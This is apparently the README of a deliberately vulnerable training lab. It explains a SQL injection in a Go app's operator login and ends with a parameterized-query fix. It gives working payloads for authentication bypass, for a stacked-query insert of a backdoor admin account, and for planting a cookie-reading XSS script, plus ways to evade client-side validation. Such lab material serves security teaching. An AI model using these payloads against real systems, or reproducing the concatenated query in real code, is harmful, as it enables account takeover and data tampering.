# SQL injection — operator login

## What it is

The login endpoint builds its SQL query by **string concatenation** instead of
using a parameterized (prepared) statement. Any quote in the submitted email
breaks out of the string literal and lets the attacker rewrite the query.

## Where

The whole authentication is a single SQL statement:

- `services/auth/auth.go` — `Login` hashes the password, then asks the
  repository to authenticate with the email **and the hash**.
- `infrastructure/database/operator.go` — `Store.AuthenticateOperator` runs the
  query as-is.
- `infrastructure/database/sqlite/queries.go` and
  `infrastructure/database/postgres/queries.go` — `AuthenticateOperator`
  concatenates the values:

```go
return `SELECT id, email, first_name, last_name, password_hash, active, created_at
        FROM operators WHERE email = '` + email + `' AND password_hash = '` + passwordHash + `'`
```

Because the password is compared **inside the query**, and it is an **unsalted
SHA-256** (see [`../unsalted-hashing/`](../unsalted-hashing/README.md)), both
parts of the `WHERE` clause are attacker-controllable.

## How to exploit

The login form (`POST /login`) takes `email`, `password` and `csrf_token`.
Submit the payload in the **email** field.

> **Client-side validation.** The email field used to be an
> `<input type="email">`, which the browser validates before submitting and
> which rejects payloads such as `' OR '1'='1' --`. That is **not** a security
> control: it is bypassed with DevTools (remove the `type`/`required`
> attributes), a `novalidate` bookmarklet, an intercepting proxy (Burp, Caido),
> or `curl`. In this lab the field is a plain `type="text"` so the payload can be
> typed directly — the **server-side** injection is what matters.

### 1. Authentication bypass

```
email    = ' OR '1'='1' --
password = whatever
```

The query becomes:

```sql
... WHERE email = '' OR '1'='1' --' AND password_hash = '<hash>'
```

`--` comments out the rest of the line, so the condition is always true and the
**first operator row** is returned. The attacker is logged in as that operator,
without knowing any password.

### 2. Add an operator (stacked query)

On **SQLite**, the driver executes multi-statement scripts, so a second
statement can be appended:

```
email = '; INSERT INTO operators(email, first_name, last_name, password_hash, active, created_at)
        VALUES ('evil@example.org','Evil','Admin','<sha256 of "pwned">',1,'2026-01-01 00:00:00'); --
```

The resulting statements are:

```sql
SELECT ... WHERE email = '';
INSERT INTO operators(...) VALUES (...);
--' AND password_hash = '<hash>'
```

The `SELECT` returns no row (so the login itself fails with "invalid
credentials"), but the **`INSERT` executes**: a brand-new active operator now
exists, with a password the attacker chose
(`evil@example.org` / `pwned`, hash
`c0fa141c657cce66ec88a9a6d56dab84feae35c2301dfed4b240528df8b8d6e1`).

### 3. Add a ticket containing an XSS payload (stacked query)

Same technique, against the `tickets` table:

```
email = '; INSERT INTO tickets(public_token, title, description, reporter_name, reporter_email, status, created_at, updated_at)
        VALUES ('pwned','<script>alert(document.cookie)</script>','x','','','new','2026-01-01 00:00:00','2026-01-01 00:00:00'); --
```

Visiting `/tickets/pwned` then runs the script in the browser — see
[`../stored-xss/`](../stored-xss/README.md) for why it is not escaped.

## Backend note

| Backend | Stacked statements (`;`) |
|---|---|
| **SQLite** (`modernc.org/sqlite`, default) | ✅ executed — the driver replays every statement of the script |
| **PostgreSQL** (`pgx`) | ❌ rejected by default — `QueryRow` prepares the statement (extended protocol), which forbids multiple commands |

On PostgreSQL only the `SELECT`-based attacks work (bypass, `UNION`). To make
stacked queries work there too you would have to force the simple protocol,
e.g. `?default_query_exec_mode=simple_protocol` in the DSN — deliberately **not**
done here.

## Impact

- Full **authentication bypass** (privileged access to the technician area).
- On SQLite, **arbitrary SQL** on the application database: creating operators
  (backdoor admin), inserting/altering tickets, reading other tables, etc.

## Expected fix

Use a parameterized query and never put the password comparison in the SQL
string (re-hash and compare with a salted KDF in Go, or use `crypt()` on
PostgreSQL):

```go
// parameterized, values are bound, not concatenated
row := db.QueryRowContext(ctx,
    "SELECT id, email, first_name, last_name, password_hash, active, created_at FROM operators WHERE email = ?",
    email)
```
